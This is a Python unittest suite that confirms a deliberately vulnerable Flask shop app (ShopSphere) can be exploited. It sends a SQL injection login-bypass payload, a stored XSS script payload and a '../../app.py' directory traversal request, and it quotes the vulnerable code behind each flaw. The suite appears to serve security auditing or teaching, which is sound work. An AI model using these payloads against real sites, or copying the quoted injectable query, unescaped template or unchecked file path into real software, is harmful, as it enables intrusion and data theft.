import unittest
import os
import sys

# Ensure UKPL directory is in Python path
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from app import app, init_app
import database

class TestSecurityExploits(unittest.TestCase):
    """
    Security Auditing & Exploit Verification Suite (OWASP Top 10).
    Verifies that the target application (ShopSphere) is vulnerable to
    SQL Injection, Stored XSS, and Directory Traversal when tested from the outside.
    """

    def setUp(self):
        self.app = app.test_client()
        self.app_context = app.app_context()
        self.app_context.push()
        init_app()
        database.clear_comments()

    def tearDown(self):
        self.app_context.pop()

    def test_sql_injection_exploit(self):
        """
        Exploit SQL Injection: bypass authentication on /login using SQL comment payload.
        The vulnerable query: f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
        Payload: username = "admin' --" causes the password check to be commented out.
        """
        payload_username = "admin' --"
        payload_password = "anypassword"

        response = self.app.post('/login', data={
            'username': payload_username,
            'password': payload_password
        }, follow_redirects=True)

        # Bypassed successfully — welcome message in Indonesian confirms login
        self.assertIn(b'Selamat datang kembali', response.data)
        self.assertIn(b'admin', response.data)

    def test_stored_xss_exploit(self):
        """
        Exploit Stored XSS: post script tags and verify they render raw in the feed.
        The template uses {{ comment.content | safe }} which bypasses Jinja2 auto-escaping.
        """
        # Log in first using session manipulation
        with self.app.session_transaction() as sess:
            sess['user'] = {'username': 'customer'}

        xss_payload = '<script>alert("StoredXSS-Audit")</script>'
        self.app.post('/comment', data={'content': xss_payload}, follow_redirects=True)

        response = self.app.get('/')
        # Script tags are served raw without escaping, confirming Stored XSS vulnerability
        self.assertIn(xss_payload.encode(), response.data)

    def test_directory_traversal_exploit(self):
        """
        Exploit Directory Traversal: read server's app.py file via path traversal.
        The vulnerable endpoint: /download?file=../../app.py
        file_path = os.path.join(MATERIALS_DIR, filename) — no path sanitization.
        """
        response = self.app.get('/download?file=../../app.py')

        # Source code is downloaded successfully, confirming directory traversal
        self.assertEqual(response.status_code, 200)
        self.assertIn(b'app = Flask(__name__)', response.data)

if __name__ == '__main__':
    unittest.main()
